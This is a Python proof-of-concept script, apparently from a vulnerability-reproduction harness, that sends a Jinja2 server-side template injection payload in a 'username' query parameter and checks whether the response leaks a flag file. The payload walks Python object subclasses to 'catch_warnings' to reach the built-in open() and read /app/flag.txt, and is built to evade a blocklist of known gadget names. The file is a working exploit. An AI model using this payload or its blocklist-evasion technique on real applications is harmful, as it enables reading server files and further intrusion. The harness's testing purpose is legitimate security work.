"""SSTI variant: object-subclasses walk, no named Jinja global.

Reaches the built-in ``open`` without touching any Jinja global name
(``lipsum``/``cycler``/``joiner``) and without ``__globals__`` or ``popen``.
It walks ``().__class__.__base__.__subclasses__()`` to ``catch_warnings`` and
reaches ``__builtins__`` through that class's ``_module`` attribute. This
defeats a blocklist of the gadget names while the vulnerable sink stays
exploitable. Same contract as ``poc_target.py``; never prints the flag.
"""
import os
import sys
import urllib.error
import urllib.parse
import urllib.request

flag = os.environ["ARES_RUN_FLAG"]
base = sys.argv[1].rstrip("/")
payload = (
    '{% for c in ().__class__.__base__.__subclasses__() %}'
    '{% if c.__name__=="catch_warnings" %}'
    '{{ c()._module.__builtins__["open"]("/app/flag.txt").read() }}'
    '{% endif %}{% endfor %}'
)
url = f"{base}/?" + urllib.parse.urlencode({"username": payload})

try:
    try:
        body = urllib.request.urlopen(url, timeout=20).read().decode("utf-8", "replace")
    except urllib.error.HTTPError as exc:  # a 4xx/5xx rejection still carries a body: no flag in it = blocked
        body = exc.read().decode("utf-8", "replace")
except Exception:  # the app did not answer (connection refused / reset / timeout)
    print("inconclusive")
    sys.exit(2)

if flag in body:  # the subclasses walk reached open() and leaked the flag file
    print("reproduced")
    sys.exit(0)
print("not_reproduced")
sys.exit(1)
